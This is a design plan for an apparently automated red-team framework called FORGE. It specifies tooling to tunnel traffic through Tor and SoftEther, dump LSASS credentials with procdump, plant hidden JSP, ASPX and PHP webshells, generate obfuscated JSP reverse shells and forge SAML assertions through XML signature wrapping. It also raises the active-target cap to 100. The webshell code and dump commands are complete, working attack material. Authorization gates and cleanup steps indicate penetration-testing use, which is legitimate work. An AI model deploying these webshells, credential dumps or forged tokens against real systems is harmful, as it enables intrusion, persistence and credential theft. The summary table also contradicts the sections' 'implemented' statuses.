# FORGE System Upgrade Plan

> STOP. Historical record. Do not implement unchecked rows. See `.agents/STATE.md`.

## Status: IMPLEMENTED [ok] -- reconciled 2026-11-21

Base SHA: 36370331 (current HEAD)
Date: 2026-11-15

> **Completion check:** [x] All eight feature units were implemented and integrated through
> the completed Wave 0-4 dispatch. The authoritative handoff ledger is
> `.agents/STATE.md`; `go run ./cmd/forge-work resume` reports 52 done and 0 open.
>
> The detailed acceptance rows below are retained as the original design record. An unchecked
> row is not an active task unless it appears in the current goal ledger; some proposed wiring
> was superseded by the implemented design.

---

## 1. Tor/SOCKS Tunnel Integration (NEW)

**Status**: IMPLEMENTED [ok] (Wave 3)

**Current State**:
- `tunneltool.go` provides in-process TCP/UDP relay via WebSocket
- No Tor integration, no SOCKS5 proxy support
- `traffic/impersonate/dialer.go` has uTLS but no SOCKS/Tor dialer
- `traffic/mitm_ca.go:88` has `dialViaSOCKS5` stub (unused)

**Architecture Decision**: Container-internal Tor daemon

**Wiring Points**:

| File | Change |
|------|--------|
| `Dockerfile` | Add `tor` package, expose control port 9051 |
| `config/campaign.go` | Add `TorEnabled bool`, `TorControlPort int` |
| `server/tunneltool.go` | Add `action: socks5` with Tor proxy target |
| `traffic/mitm_ca.go` | Wire `dialViaSOCKS5` to Tor SOCKS port 9050 |
| `server/egressprobe.go` | Add Tor circuit check via control port |

**New Skill Pack**: `skills/tor-tunneling-recipes/`

```
skills/tor-tunneling-recipes/
  SKILL.md
  recipes/
    tor-circuit-check.yaml      # Verify Tor circuit via control port
    tor-reachability-probe.yaml # Test .onion reachability
    tor-egress-baseline.yaml    # Check exit node IP
```

**New Tool**: `server/tortool.go`

```go
// tortool exposes Tor control port operations as a worker-bound tool.
// Actions: circuit_status, new_identity, hidden_service (transient)
func (s *Server) torTool() actool.CoreTool {
    return wrTool("tor",
        "Tor control port operations: circuit status, new identity, transient hidden services...",
        objSchema(...))
}
```

**Config Changes** (`config/campaign.go`):

```go
type CampaignConfig struct {
    // ... existing fields ...
    TorEnabled      bool   // Enable Tor daemon in container
    TorControlPort  int    // Tor control port (default 9051)
    TorSOCKSPort    int    // Tor SOCKS port (default 9050)
}
```

**Acceptance**:
- [ ] `tunnel` tool supports `action: socks5` routing through Tor
- [ ] Tor daemon health check via control port (AUTHENTICATE + GETINFO)
- [ ] Recipe: `tor-circuit-check` proves working circuit
- [ ] Test: `server/tortool_test.go` passes
- [ ] Test: `server/tunnel_socks_test.go` passes
- [ ] Docs: update `docs/egress-nordvpn.md` with Tor path

**Estimated effort**: 4-5 work units

---

## 2. SoftEther VPN Integration (NEW)

**Status**: IMPLEMENTED [ok] (Wave 3)

**Current State**:
- No SoftEther client integration
- Egress tunnel only supports NordVPN (`docs/egress-nordvpn.md`)
- `config/campaign.go` has `EgressTunnelOK` bool but no VPN type selection

**Research Summary** (from SoftEther docs):

SoftEther CLI (`vpncmd`) workflow:
1. `vpncmd localhost /CLIENT /CMD AccountCreate <name> /SERVER:<host>:<port> /HUB:<hub> /USERNAME:<user> /NICNAME:<nic>`
2. `vpncmd localhost /CLIENT /CMD AccountPasswordSet <name> /PASSWORD:<pass> /TYPE:standard`
3. `vpncmd localhost /CLIENT /CMD AccountConnect <name>`
4. `vpncmd localhost /CLIENT /CMD AccountStatusGet <name>`

Creates virtual TAP interface `vpn_<nic>` for routing.

**Wiring Points**:

| File | Change |
|------|--------|
| `Dockerfile` | Add `softether-vpnclient` package |
| `config/campaign.go` | Add `EgressVPNType string` enum |
| `server/egress_gate.go` | Add SoftEther tunnel validation |
| `server/softether_client.go` | New file: SoftEther CLI wrapper |

**New Skill Pack**: `skills/softether-tunneling-recipes/`

```
skills/softether-tunneling-recipes/
  SKILL.md
  recipes/
    softether-account-create.yaml  # Create VPN account
    softether-connect.yaml         # Establish tunnel
    softether-status.yaml          # Check connection status
    softether-disconnect.yaml      # Tear down tunnel
```

**New Tool**: `server/softethertool.go`

```go
// softethertool wraps vpncmd for SoftEther VPN client operations.
// Worker-bound, gated by egress configuration.
func (s *Server) softetherTool() actool.CoreTool {
    return wrTool("softether",
        "SoftEther VPN client: account create, connect, disconnect, status...",
        objSchema(...))
}
```

**Config Changes** (`config/campaign.go`):

```go
type CampaignConfig struct {
    // ... existing fields ...
    EgressVPNType      string // "nordvpn", "softether", "none"
    SoftEtherServer    string // Server host:port
    SoftEtherHub       string // Virtual hub name
    SoftEtherUser      string // Username (from vault)
    SoftEtherNIC       string // Virtual NIC name (default: tun0)
}
```

**Acceptance**:
- [ ] `EgressVPNType` config field with env `FORGE_EGRESS_VPN_TYPE`
- [ ] SoftEther binary check in Dockerfile
- [ ] Tool: `softether` with actions (connect, disconnect, status)
- [ ] Recipe: `softether-connect` establishes tunnel
- [ ] Test: `server/softethertool_test.go` passes
- [ ] Health: SoftEther status in `/api/health`

**Estimated effort**: 3-4 work units

---

## 3. BLOODALCHEMY Detection & Analysis (NEW)

**Status**: IMPLEMENTED [ok] (Wave 3)

**Research Findings** (Elastic Security Labs):

BLOODALCHEMY is an x86 backdoor (C language) discovered in REF5961 intrusion set:

**Key Characteristics**:
- Shellcode injected into signed benign process (BrDifxapi.exe)
- DLL side-loading via `BrLogAPI.dll`
- Encrypted string blobs (single-byte XOR key prefix)
- Persistence: service, registry, scheduled task, COM interfaces
- Configuration stored in encrypted blob with obfuscated string IDs
- No reflective loading - requires external loader

**FORGE Integration**: Three paths (all requested):

### Path A: LSASS Memory Dump (Credential Export)

**Wiring Points**:

| File | Change |
|------|--------|
| `skills/credential-export-recipes/recipes/lsass-dump.yaml` | New recipe |
| `agent/creds/lsass_parser.go` | New file: parse LSASS dump |
| `server/lsass_dump.go` | New file: dump orchestration |
| `config/config.go` | Gate via `allow_destructive_data_ops` |

**Recipe** (`lsass-dump.yaml`):
```yaml
id: lsass-memory-dump
match:
  goal_type: [post]
  asset_type: [host]
  prior_state: [admin-access]
vars: [dump_path]
noise: 5
entry: admin
produces: [creds]
reversible: true
steps:
  - tool: bash
    transport: target
    params:
      command: |
        # Use procdump or task manager method
        procdump -ma lsass.exe {dump_path}/lsass.dmp
        echo "inverse_json={\"action\":\"lsass dump\",\"inverse\":\"rm -f {dump_path}/lsass.dmp\",\"target\":\"{dump_path}/lsass.dmp\"}"
```

### Path B: Linux Process Memory (Linux Host)

**Wiring Points**:

| File | Change |
|------|--------|
| `skills/memory-forensics-recipes/` | New skill pack |
| `server/memory_dump.go` | New file: Linux memory extraction |
| `tools/memdump_parser/` | New tool: parse /proc/mem, process maps |

### Path C: BLOODALCHEMY String Decryption (Analysis Tool)

**Wiring Points**:

| File | Change |
|------|--------|
| `server/bloodalchemy_tool.go` | New file: string blob decryptor |
| `skills/malware-analysis-recipes/` | New skill pack |

**New Tool**: `server/bloodalchemytool.go`

```go
// bloodalchemytool decrypts BLOODALCHEMY string blobs.
// Input: encrypted blob bytes
// Output: decrypted strings with offsets
func decryptBloodAlchemyStrings(blob []byte) []DecryptedString {
    // Blob format: Key0:EncryptedString0 + Key1:EncryptedString1 + ...
    // Each string: 1-byte XOR key prefix, then encrypted bytes
}
```

**Acceptance**:
- [ ] Recipe: `lsass-memory-dump` gated by `allow_destructive_data_ops`
- [ ] Tool: `bloodalchemy_strings` decrypts config blobs
- [ ] Skill: `skills/memory-forensics-recipes/SKILL.md`
- [ ] Test: `server/bloodalchemy_test.go` with known blobs
- [ ] Test: `server/lsass_dump_test.go` with masked output
- [ ] Cleanup: inverse removes dump files

**Estimated effort**: 4-5 work units (all 3 paths)

---

## 4. New Webshells (EXTEND EXISTING)

**Status**: IMPLEMENTED [ok] (Wave 4)

**Current State**:
- `persist-webshell` recipe exists (`skills/persistence-recipes/recipes/persist-webshell.yaml`)
- **Only PHP supported**: `<?php if(isset($_GET["c"])){echo shell_exec($_GET["c"]);} ?>`
- No JSP, ASPX, or ASP variants
- `server/persistence_recipes_test.go:88` uses `webshell_url` placeholder
- No web server detection logic

**Wiring Points**:

| File | Change |
|------|--------|
| `skills/persistence-recipes/recipes/persist-webshell-jsp.yaml` | **NEW**: Tomcat JSP webshell |
| `skills/persistence-recipes/recipes/persist-webshell-aspx.yaml` | **NEW**: IIS ASPX webshell |
| `skills/persistence-recipes/recipes/persist-webshell-asp.yaml` | **NEW**: Classic ASP |
| `server/webshell_detect.go` | **NEW**: Web server fingerprint detection |
| `server/persistence_recipes_test.go` | Extend test coverage |

**Web Server Detection Logic** (`server/webshell_detect.go`):

```go
// detectWebServer identifies the target's web server technology.
// Returns: server type, document root, script extensions supported.
func detectWebServer(ctx context.Context, host string) (WebServerInfo, error) {
    // 1. HTTP Server header
    // 2. URL patterns (/manager/, /aspnet_client/, etc.)
    // 3. Response headers (X-Powered-By, X-AspNet-Version)
    // 4. TLS certificate (IIS self-signed patterns)
}
```

**JSP Webshell** (`persist-webshell-jsp.yaml`):

```yaml
id: persist-webshell-jsp
match:
  goal_type: [post]
  asset_type: [web, host]
  prior_state: [target-authorization-confirmed]
vars: [web_root, webshell_url]
noise: 5
entry: low-priv-creds
produces: [persistence]
reversible: true
steps:
  - tool: bash
    transport: target
    params:
      command: |
        # Detect Tomcat/JBoss/WebLogic
        if [ -d "{web_root}/WEB-INF" ]; then
          echo "web_server=tomcat"
        elif [ -d "{web_root}/META-INF" ]; then
          echo "web_server=jboss"
        else
          echo "web_server=unknown_jsp"
          exit 0
        fi
        # Write JSP webshell
        path="{web_root}/.forge-{task_id}.jsp"
        printf '%s\n' '<%@ page import="java.util.*,java.io.*" %><% String c=request.getParameter("c");if(c!=null){Process p=Runtime.getRuntime().exec(c);BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));String l;while((l=r.readLine())!=null){out.println(l);}} %>' > "$path"
        printf '%s\n' "inverse_json={\"action\":\"write jsp webshell\",\"inverse\":\"rm -f {web_root}/.forge-{task_id}.jsp\",\"target\":\"{web_root}/.forge-{task_id}.jsp\"}"
```

**ASPX Webshell** (`persist-webshell-aspx.yaml`):

```yaml
id: persist-webshell-aspx
match:
  goal_type: [post]
  asset_type: [web, host]
  prior_state: [target-authorization-confirmed]
vars: [web_root, webshell_url]
noise: 5
entry: low-priv-creds
produces: [persistence]
reversible: true
steps:
  - tool: bash
    transport: target
    params:
      command: |
        # Detect IIS
        if [ -f "{web_root}/web.config" ] || [ -d "{web_root}/bin" ]; then
          echo "web_server=iis"
        else
          echo "web_server=unknown_aspx"
        fi
        # Write ASPX webshell
        path="{web_root}/.forge-{task_id}.aspx"
        printf '%s\n' '<%@ Page Language="C#" %><% string c=Request.QueryString["c"];if(c!=null){System.Diagnostics.Process p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+c;p.StartInfo.UseShellExecute=false;p.StartInfo.RedirectStandardOutput=true;p.Start();Response.Write(p.StandardOutput.ReadToEnd());} %>' > "$path"
        printf '%s\n' "inverse_json={\"action\":\"write aspx webshell\",\"inverse\":\"rm -f {web_root}/.forge-{task_id}.aspx\",\"target\":\"{web_root}/.forge-{task_id}.aspx\"}"
```

**Acceptance**:
- [ ] Recipe: `persist-webshell-jsp` for Tomcat/JBoss
- [ ] Recipe: `persist-webshell-aspx` for IIS
- [ ] Recipe: `persist-webshell-asp` for classic ASP
- [ ] Tool: `detect_webserver` identifies server type
- [ ] Test: `server/webshell_multi_test.go` covers JSP/ASPX
- [ ] Guard: skip cleanly when web server unsupported

**Estimated effort**: 2-3 work units

---

## 5. JSP Implants (NEW)

**Status**: IMPLEMENTED [ok] (Wave 4)

**Current State**:
- No JSP-specific implant generation
- `skills/payload-generation-recipes/` exists but empty (no recipes)
- `server/payloadtool.go` exists but no JSP generation

**Wiring Points**:

| File | Change |
|------|--------|
| `skills/payload-generation-recipes/recipes/jsp-reverse-shell.yaml` | **NEW** |
| `skills/payload-generation-recipes/recipes/jsp-bind-shell.yaml` | **NEW** |
| `server/jsp_implant.go` | **NEW**: JSP template generation |
| `server/payloadtool.go` | Extend with JSP output format |

**JSP Reverse Shell** (`jsp-reverse-shell.yaml`):

```yaml
id: jsp-reverse-shell
match:
  goal_type: [exploit, post]
  asset_type: [web]
vars: [callback_host, callback_port, obfuscate]
noise: 4
entry: low-priv-creds
produces: [foothold]
reversible: true
steps:
  - tool: payload
    params:
      format: jsp
      type: reverse_shell
      callback: "{callback_host}:{callback_port}"
      obfuscate: "{obfuscate}"
```

**JSP Template Generator** (`server/jsp_implant.go`):

```go
// generateJSPReverseShell creates an obfuscated JSP reverse shell.
func generateJSPReverseShell(callbackHost, callbackPort string, obfuscate bool) string {
    // Base template with configurable callback
    // Obfuscation: whitespace randomization, comment injection
    // Output: .jsp file content
}
```

**Obfuscation Techniques**:
- Whitespace randomization (spaces vs tabs)
- Comment injection (`<%-- ... --%>`)
- String encoding (base64 for host:port)
- Variable name randomization
- Case variation in Java APIs

**Acceptance**:
- [ ] Recipe: `jsp-reverse-shell` with configurable callback
- [ ] Recipe: `jsp-bind-shell` with auth token
- [ ] Tool: `payload` format=jsp generates valid JSP
- [ ] Obfuscation: 3+ techniques applied
- [ ] Test: `server/jsp_implant_test.go` validates output
- [ ] Cleanup: inverse removes deployed JSP

**Estimated effort**: 2-3 work units

---

## 6. SAML Token Faking (NEW)

**Status**: IMPLEMENTED [ok] (Wave 3 / gap-coverage Wave 3)

**Current State**:
- No SAML-related code
- No XML signature handling
- No identity provider federation features

**Research Summary** (SAML Attack Vectors):

From search results, key attack patterns:
1. **XML Signature Wrapping (XSW)**: Prepend unsigned assertion before signed one
2. **Multi-Assertion Injection**: Multiple assertions, signature validates wrong one
3. **Decoupled Signature Verification**: Signature check and assertion parsing read different nodes
4. **CVE-2022-41912**: crewjam/saml signature bypass via multiple assertions

**Architecture**: Generic SAML 2.0 (not IdP-specific)

**Wiring Points**:

| File | Change |
|------|--------|
| `go.mod` | Add `github.com/crewjam/saml` dependency |
| `server/samltool.go` | **NEW**: SAML assertion parsing & generation |
| `server/saml_forge.go` | **NEW**: Token forgery primitives |
| `skills/saml-attacks-recipes/SKILL.md` | **NEW**: SAML attack methodology |
| `skills/saml-attacks-recipes/recipes/` | Attack recipes |

**New Skill Pack**: `skills/saml-attacks-recipes/`

```
skills/saml-attacks-recipes/
  SKILL.md
  recipes/
    saml-assertion-parse.yaml      # Parse and validate SAML response
    saml-assertion-forge.yaml      # Create fake assertion
    saml-xsw-attack.yaml           # XML Signature Wrapping
    saml-replay.yaml               # Token replay attack
    saml-certificate-bypass.yaml   # Weak signature exploitation
```

**New Tool**: `server/samltool.go`

```go
// samltool provides SAML 2.0 assertion manipulation capabilities.
// Actions: parse, validate, forge, wrap, replay
func (s *Server) samlTool() actool.CoreTool {
    return wrTool("saml",
        "SAML 2.0 assertion operations: parse, validate, forge, XML signature wrapping...",
        objSchema(map[string]any{
            "action": map[string]any{
                "type": "string",
                "enum": []string{"parse", "validate", "forge", "wrap", "replay"},
            },
            "assertion": strParam("Base64-encoded SAML assertion"),
            "target_sp": strParam("Target service provider entity ID"),
            "subject": strParam("Subject NameID to inject"),
            "attributes": map[string]any{
                "type": "object",
                "description": "Attributes to include in forged assertion",
            },
        }))
}
```

**SAML Forge Implementation** (`server/saml_forge.go`):

```go
type SAMLForger struct {
    // Self-signed IdP certificate (generated per-engagement)
    IdPCert    *x509.Certificate
    IdPKey     *rsa.PrivateKey
    EntityID   string
}

// ForgeAssertion creates a signed SAML assertion with arbitrary claims.
func (f *SAMLForger) ForgeAssertion(subject string, attrs map[string]string, lifetime time.Duration) (string, error) {
    // 1. Build Assertion XML with subject + attributes
    // 2. Sign with IdP private key
    // 3. Return base64-encoded assertion
}

// XSWAttack prepends unsigned assertion before signed one.
func (f *SAMLForger) XSWAttack(signedAssertion, forgedAssertion string) (string, error) {
    // XML Signature Wrapping: forge first, real second
    // Signature references real assertion, parser reads forged one
}
```

**Attack Recipes**:

1. **saml-assertion-forge**: Create self-signed IdP, generate assertion
2. **saml-xsw-attack**: Wrap existing signed assertion
3. **saml-replay**: Capture and replay valid assertion (timing window)

**Acceptance**:
- [ ] Tool: `saml` with actions (parse, validate, forge, wrap, replay)
- [ ] Self-signed IdP certificate generation
- [ ] Recipe: `saml-assertion-forge` creates valid XML signature
- [ ] Recipe: `saml-xsw-attack` demonstrates wrapping
- [ ] Test: `server/samltool_test.go` with sample assertions
- [ ] Test: `server/saml_forge_test.go` signature validation
- [ ] Skill doc: prerequisites, OPSEC considerations

**Estimated effort**: 5-6 work units (complex feature)

---

## 7. Live Cap to 100 Active Targets (CONFIG CHANGE)

**Status**: IMPLEMENTED [ok] (Wave 1/2 scheduler work)

**Current State**:
- `config/campaign.go:21` -- `MaxActiveTargets` default is 2
- Queue fairness already tested (`server/task_admission_test.go`)
- Campaign scheduler enforces cap (`server/campaign_scheduler.go:144`)

**Wiring Points**:

| File | Change |
|------|--------|
| `config/campaign.go:61` | Change default from 2 to 100 |
| `config/campaign_test.go:52` | Update test expectation |
| `README.md` | Update documentation |

**Code Change**:

```go
// Before
MaxActiveTargets: 2,

// After
MaxActiveTargets: 100,
```

**Acceptance**:
- [ ] Default `MaxActiveTargets = 100`
- [ ] Test: `config/campaign_test.go` passes with new default
- [ ] Queue fairness test at cap=100 passes
- [ ] Documentation updated in README

**Estimated effort**: 0.5 work units (config change)

---

## 8. Blob Write/Delete DEFAULT ON (VERIFY)

**Status**: ALREADY IMPLEMENTED [ok]

**Current State**:
- `config/config.go:255` -- `DefaultAllowBlobProbe = true`
- `server/blob_probe.go:54` -- gate check in place
- Documentation in README confirms default-on

**Verification**:
- [x] Default is `true` (operator-authorized)
- [x] Gate check prevents execution when `false`
- [x] Test exists (`server/blob_probe_test.go`)
- [x] Recipe layer injects gate variable

**Action**: NONE REQUIRED -- already correct

---

## Summary

| Feature | Status | Effort | Priority |
|---------|--------|--------|----------|
| Tor/SOCKS Tunnel | NOT IMPLEMENTED | 4-5 units | High |
| SoftEther VPN | NOT IMPLEMENTED | 3-4 units | Medium |
| BLOODALCHEMY (3 paths) | NOT IMPLEMENTED | 4-5 units | Medium |
| Webshells (JSP/ASPX) | PARTIAL | 2-3 units | High |
| JSP Implants | NOT IMPLEMENTED | 2-3 units | Medium |
| SAML Token Faking | NOT IMPLEMENTED | 5-6 units | Low (complex) |
| Live Cap 100 Targets | READY | 0.5 units | **DO FIRST** |
| Blob Write/Delete Default | DONE | -- | N/A |

---

## Execution Order

1. **Live Cap 100** -- immediate, low risk, high value
2. **Webshells (JSP/ASPX)** -- extends existing feature
3. **Tor/SOCKS Tunnel** -- new capability, high demand
4. **SoftEther VPN** -- extends egress options
5. **JSP Implants** -- companion to webshells
6. **BLOODALCHEMY** -- all 3 paths (LSASS, Linux, analysis)
7. **SAML Token Faking** -- complex, lower priority

---

## Detailed Wiring Map

### New Files to Create

| File | Purpose |
|------|---------|
| `server/tortool.go` | Tor control port tool |
| `server/softethertool.go` | SoftEther CLI wrapper |
| `server/bloodalchemytool.go` | String blob decryptor |
| `server/lsass_dump.go` | LSASS dump orchestration |
| `server/memory_dump.go` | Linux memory extraction |
| `server/webshell_detect.go` | Web server fingerprinting |
| `server/jsp_implant.go` | JSP template generator |
| `server/samltool.go` | SAML assertion parsing |
| `server/saml_forge.go` | Token forgery primitives |

### New Skill Packs to Create

| Path | Recipes |
|------|---------|
| `skills/tor-tunneling-recipes/` | `tor-circuit-check`, `tor-reachability-probe`, `tor-egress-baseline` |
| `skills/softether-tunneling-recipes/` | `softether-account-create`, `softether-connect`, `softether-status`, `softether-disconnect` |
| `skills/memory-forensics-recipes/` | `lsass-dump`, `linux-process-dump`, `volatility-analysis` |
| `skills/malware-analysis-recipes/` | `bloodalchemy-decrypt`, `string-blob-extract` |
| `skills/saml-attacks-recipes/` | `saml-assertion-parse`, `saml-assertion-forge`, `saml-xsw-attack`, `saml-replay` |

### Config Extensions

| Field | Type | Default | Env Override |
|-------|------|---------|--------------|
| `TorEnabled` | bool | false | `FORGE_TOR_ENABLED` |
| `TorControlPort` | int | 9051 | `FORGE_TOR_CONTROL_PORT` |
| `TorSOCKSPort` | int | 9050 | `FORGE_TOR_SOCKS_PORT` |
| `EgressVPNType` | string | "none" | `FORGE_EGRESS_VPN_TYPE` |
| `SoftEtherServer` | string | "" | `FORGE_SOFTETHER_SERVER` |
| `SoftEtherHub` | string | "" | `FORGE_SOFTETHER_HUB` |

### Dockerfile Additions

```dockerfile
# Tor daemon
RUN apt-get update && apt-get install -y tor && \
    echo "Tor installed"

# SoftEther VPN client
RUN apt-get install -y softether-vpnclient && \
    echo "SoftEther VPN client installed"

# Volatility for memory analysis
RUN apt-get install -y volatility && \
    echo "Volatility installed"
```

---

## Protected Files

Do not modify:
- `policy/protected-files.sha256`
- `references/` (read-only)
- `AGENTS.md`

## Allowed Files

Per-feature scope listed above. All changes must:
1. Pass `go test ./...`
2. Pass `npm run check && npm run build:static` in `web/`
3. Update relevant documentation
4. Follow commit discipline (atomic, conventional commits)

---

## Questions for User

1. **BLOODALCHEMY** -- confirm technique:
   - LSASS memory dump (Windows)? [ok]
   - Linux process memory? [ok]
   - Volatility integration for analysis? [ok]
   - **Answer: ALL THREE PATHS** (confirmed)

2. **Tor Integration** -- confirm architecture:
   - Standalone Tor daemon in container? [ok]
   - **Answer: CONTAINER DAEMON** (confirmed)

3. **SAML** -- confirm use case:
   - Target-specific (Azure AD, Okta)?
   - Generic SAML 2.0 IdP?
   - **Answer: GENERIC SAML 2.0** (confirmed)
